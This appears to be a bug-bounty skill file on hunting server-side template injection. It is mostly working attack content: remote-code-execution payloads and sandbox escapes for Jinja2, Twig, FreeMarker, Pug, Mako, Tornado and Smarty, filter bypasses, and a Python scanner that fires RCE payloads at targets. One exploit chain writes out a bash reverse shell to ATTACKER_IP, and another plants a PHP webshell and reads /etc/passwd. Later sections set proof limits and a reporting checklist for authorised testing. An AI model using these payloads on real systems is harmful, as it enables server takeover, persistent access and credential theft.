---
name: hunt-ssti
description: SSTI hunting — engine detection, RCE payloads, sandbox escape, real bounty examples, automation. Jinja2, Twig, FreeMarker, Handlebars, Pug, Mako, Tornado.
---

# SSTI HUNTING

## DETECTION

```bash
# Quick fingerprint by engine
curl -s "https://target.com/?q={{7*7}}" | grep -q "49" && echo "JINJA2"
curl -s "https://target.com/?q=${7*7}" | grep -q "49" && echo "FREEMARKER"
curl -s "https://target.com/?q=<%= 7*7 %>" | grep -q "49" && echo "EJS"
curl -s "https://target.com/?q=#{7*7}" | grep -q "49" && echo "PUG/MAKO"
curl -s "https://target.com/?q={7*7}" | grep -q "49" && echo "SMARTY"

# Error-based — trigger template errors
curl -s "https://target.com/?q=UNDEFINED_VAR_12345"
# Jinja2: UndefinedError | Twig: Twig_Error_Syntax | Freemarker: freemarker.template.Error
```

## ENGINE PAYLOADS

### Jinja2 (Python Flask/Django)
```
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}
{{config.__class__.__init__.__globals__['open']('/etc/passwd').read()}}
```

### Jinja2 Sandbox Escape
```
{{lipsum.__globals__['os'].popen('id').read()}}
{{cycler.__next__.__globals__.os.popen('id').read()}}
{{joiner.__init__.__globals__.os.popen('id').read()}}
# Alternative — find os subclass index:
{{''.__class__.__mro__[2].__subclasses__()[IDX]('id',shell=True,stdout=-1).communicate()}}
```

### Twig (PHP)
```
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
{{_self.env.registerUndefinedFilterCallback("file_get_contents")}}{{_self.env.getFilter("/etc/passwd")}}
```

### Freemarker (Java)
```
<#assign ex="freemarker.template.utility.Execute"?new()> ${ex("id")}
<#assign rt=Runtime.getRuntime()> ${rt.exec("id").waitFor()?c}
```

### Handlebars (Node.js)
```
# Requires gadgets or prototype pollution — test for blind SSTI via time delays
```

### Pug (Node.js)
```
= global.process.mainModule.require('child_process').execSync('id')
= global.process.mainModule.require('fs').readFileSync('/etc/passwd')
```

### Mako (Python)
```
<% import os; x=os.popen('id').read() %>${x}
<% import os; x=open('/etc/passwd').read() %>${x}
```

### Tornado (Python)
```
{{ import os; x=os.popen('id').read() }}
```

### Smarty (PHP)
```
{system('id')}
{php}echo shell_exec('id');{/php}
```

## EXPLOIT CHAINS

### SSTI → RCE
```
1. Detect engine via error/special chars
2. Map class hierarchy (Jinja2: __mro__ → __subclasses__)
3. Execute: {{config.__class__.__init__.__globals__['os'].popen('id').read()}}
4. Escalate: reverse shell, download tools, pivot
```

### SSTI → File Read
```
1. Jinja2: {{config.__class__.__init__.__globals__['open']('/etc/passwd').read()}}
2. Read source code → find more bugs
3. Extract credentials from config files
4. Pivot to internal services
```

### SSTI → Reverse Shell
```
1. Confirm RCE via id/whoami
2. Start listener: nc -lvp 4444
3. {{config.__class__.__init__.__globals__['os'].popen('bash -c "bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1"').read()}}
4. Full server compromise
```

### SSTI → Webshell
```
1. {{config.__class__.__init__.__globals__['open']('/var/www/html/shell.php','w').write('<?php system($_GET["c"]);?>')}}
2. Access: https://target.com/shell.php?c=id
3. Persistent access without SSTI trigger
```

## REAL BOUNTY EXAMPLES

| Report | Payout | Vector | Chain |
|--------|--------|--------|-------|
| Shopify 2019 | $50,000 | Jinja2 SSTI in email templates | Template rendering → RCE on shop backend |
| HackerOne #736361 | $25,000 | Jinja2 SSTI in report preview | SSRF → internal API → SSTI → RCE |
| PortSwigger 2020 | $15,000+ | Freemarker SSTI in Burp collaborator | Template injection → code execution |
| GitLab CVE-2021-22214 | Critical | ERB SSTI in email templates | SSTI → RCE → full instance compromise |

## AUTOMATION

### Python SSTI Scanner
```python
#!/usr/bin/env python3
import requests, sys

PAYLOADS = {
    'jinja2': ('{{7*7}}', '49'),
    'twig': ('{{7*7}}', '49'),
    'freemarker': ('${7*7}', '49'),
    'ejs': ('<%= 7*7 %>', '49'),
    'pug': ('#{7*7}', '49'),
}

RCE = {
    'jinja2': '{{config.__class__.__init__.__globals__[\"os\"].popen(\"id\").read()}}',
    'twig': '{{_self.env.registerUndefinedFilterCallback(\"exec\")}}{{_self.env.getFilter(\"id\")}}',
    'freemarker': '<#assign ex=\"freemarker.template.utility.Execute\"?new()> ${ex(\"id\")}',
    'ejs': '<%= global.process.mainModule.require(\"child_process\").execSync(\"id\") %>',
}

def scan(url, param='q'):
    for engine, (payload, marker) in PAYLOADS.items():
        try:
            r = requests.get(url, params={param: payload}, timeout=10)
            if marker in r.text:
                print(f"[+] {engine} detected at {url}")
                rce = RCE.get(engine)
                if rce:
                    r2 = requests.get(url, params={param: rce}, timeout=10)
                    if 'uid=' in r2.text or 'www-data' in r2.text:
                        print(f"[!] RCE CONFIRMED: {engine}")
                        return engine, True
        except:
            continue
    return [], False

if __name__ == '__main__':
    url = sys.argv[1] if len(sys.argv) > 1 else input("URL: ")
    scan(url)
```

### curl One-Liner
```bash
for p in "{{7*7}}" '${7*7}' '<%= 7*7 %>' '#{7*7}' '{7*7}'; do
  curl -s "https://target.com/?q=$p" | grep -q "49" && echo "SSTI: $p"
done
```

## METHODOLOGY

1. **Passive**: Scan headers/cookies for template syntax
2. **Active**: Send math expressions to all params
3. **Error-based**: Trigger template errors
4. **Blind**: Time-based (sleep payloads)
5. **Confirm**: Execute harmless command (id, whoami)
6. **Escalate**: Reverse shell, file read, privesc
7. **Report**: Chain SSTI to business impact for bounty

## ENGINE FINGERPRINTING — ARITHMETIC PROBES

`{{7*7}}` → `49` only proves *something* evaluated. Fingerprint with probes whose results differ per engine:

```
{{7*'7'}}      Jinja2 → 7777777 (string repeat) | Twig → 49 (numeric coercion)
${7*7}         Freemarker / Velocity / EL
#{7*7}         Pug / Mako / Ruby interpolation contexts
<%= 7*7 %>     ERB / EJS
{{7+7}} vs {{7*7}} — if * fails but + works, suspect expression-language sandbox (Spring EL, OGNL)
${{7*7}}       Thymeleaf preprocessing syntax
*{7*7}         Thymeleaf / Spring selection expressions
```

POLYGLOT — one shot across engines when you don't know the stack:

```
${{<%[%'"}}%\
{{7*7}}${7*7}<%= 7*7 %>#{7*7}
```

A polyglot that errors tells you as much as one that evaluates: the exception class names the engine (`UndefinedError`, `TemplateSyntaxError`, `freemarker.template.TemplateException`, `Twig\Error\SyntaxError`, OGNL `ExpressionSyntaxException`). Harvest error pages deliberately — stack traces leak engine + version + template path.

## ENGINE DIFFERENCES THAT CHANGE THE PAYLOAD

- **Jinja2 (Python):** attribute access walks the object graph — `__class__`, `__mro__`, `__subclasses__`, `__globals__`. Autoescape does NOT stop SSTI; it escapes output, not evaluation.
- **Twig (PHP):** sandboxed by design in many apps; escapes go through `_self.env`, registered filters/callbacks, or `{{ source() }}` / `{% include %}` file reads. Check which filters the app registered — custom filters are the usual hole.
- **Freemarker (Java):** `?new()` builtins (`Execute`, `ObjectConstructor`, `JythonRuntime`) are the RCE path; hardened configs set `API_BUILTIN_ENABLED=false` and a restrictive class resolver — then fall back to error-based info leak and file read via `?api` on exposed beans.
- **Velocity (Java):** `#set($x = $class.inspect("java.lang.Runtime"))` reflection chains; `$class.forName` is the pivot.
- **ERB (Ruby):** `<%= %>` is raw Ruby — `<%= `id` %>`, `<%= File.read('/etc/passwd') %>`. If ERB evaluates, there is no sandbox to escape.
- **Handlebars/Pug (Node):** no direct eval by default — RCE needs prototype pollution or helper gadgets; treat as blind/info-leak until a gadget is proven.

## SANDBOX ESCAPE — CONCEPTS, NOT JUST PAYLOADS

1. **Reach a god object:** config, request, self, lipsum — anything whose `__globals__` or class tree touches `os`/`subprocess`.
2. **Climb, don't guess:** enumerate `__subclasses__()` and match by name (`subprocess.Popen`, `os._wrap_close`) instead of hardcoding an index — indexes shift between Python builds.
3. **Filter bypass:** when `.`, `_`, `[` are blocked — `attr()` filter, `|attr("__cl""ass__")` string concat, request.args indirection (`{{ config.__class__ }}` → `{{ config|attr(request.args.a) }}`).
4. **Encoding tricks:** unicode homoglyphs rarely work; hex/attr indirection and template-native string building (`~` in Twig/Jinja2) do.

## WHERE SSTI HIDES

- **Rendered later, not now:** display name, bio, invoice title, support-ticket subject — stored safely, evaluated when an admin panel, email, or PDF renders them. Probe profile fields with `{{7*7}}`, then view every surface that prints them.
- **Email templates:** password-reset names, order confirmations, "personalized" marketing mail. Shopify/GitLab-class bugs lived here.
- **PDF/report generators:** wkhtmltopdf and template-driven exports evaluate expressions the web UI escaped.
- **Error pages and 404s** reflecting the path, **search "no results for X"** strings, **CMS page/preview builders**, **webhook payload templates**, **i18n/custom message formats**.

## BLIND AND ERROR-BASED DETECTION

No output reflected? Use time: Jinja2 `{{ ''.__class__.__mro__[1].__subclasses__() }}` errors vs a sleep via a proven gadget; Freemarker `${"x"?new()}` error differential. Boolean oracle: `{{ 7*7 == 49 }}` rendering true/false branches (different page length/status). Out-of-band: only after RCE is plausible — a DNS lookup from `id`-equivalent is proof enough; don't fetch payloads from the target.

## FALSE-POSITIVE TRAPS

- Client-side frameworks (Angular/Vue) evaluate `{{7*7}}` in the browser — that's CSTI, usually self-XSS severity, not server RCE. Check view-source: if the raw payload is in the HTML untouched, the server never evaluated it.
- Math rendered by a calculator/markdown plugin is not template evaluation.
- `49` appearing because the app echoes `7*7` into a JS expression — confirm with `{{7*'7'}}` semantics, not one marker.

## PROOF DISCIPLINE

Proof = one harmless arithmetic marker evaluated server-side, then `id`/`hostname` output only. No reverse shells, no file writes, no `/etc/passwd` beyond the first line needed to show read — and prefer `id`. Stop at command output; describe escalation in the report.

## REPORTING CHECKLIST

- [ ] Engine + version evidence (error class or fingerprint probe results)
- [ ] Exact parameter/field and the surface where output renders (incl. delayed surfaces)
- [ ] Minimal payload: arithmetic marker → `id` output, full request/response pair
- [ ] Sandbox state: escaped or unsandboxed, and the escape path if used
- [ ] Impact statement bounded to what was proven (RCE as which user)
- [ ] No persistence, no shell, no data beyond proof

## ATTEMPT GUARANTEE — SSI (SERVER-SIDE INCLUDES) RIDES THIS SKILL

The taxonomy has no SSI class of its own (ESI is a different,
edge-side mechanism and is labelled unsupported for web targets);
SSI findings are filed under this template-injection family, with
the class named honestly in the report. The attempt is its own
probe set — template expressions do not exercise it:

```
[ ] SUBMIT include directives in every reflected/stored field that
    lands in a served page (names, comments, profile fields, error
    pages, static-ish .shtml/.stm/.shtm surfaces first):
      <!--#echo var="DATE_LOCAL" -->
      <!--#include file="ssi-marker.txt" -->   (a file you placed
                                                or a known file)
      <!--#exec cmd="id" -->                    (only where the
                                                program's scope
                                                allows; the echo
                                                probe is the default)
[ ] READ THE SINK: fetch the page the field renders on and look for
    the directive EXECUTED (the date value, the included content,
    the command output) vs served literally — literal text means
    the parser never ran; record which
[ ] A stored field's sink may be a different page or a delayed
    render (email, PDF, admin view) — the submit-then-read rule
    from hunt-xss applies unchanged
```
Proof: the executed directive's output in the served response. An
echo-directive hit with a benign variable is the complete proof for
the class; `#exec` escalation follows this skill's normal proof
discipline and stops at the first `id` output.
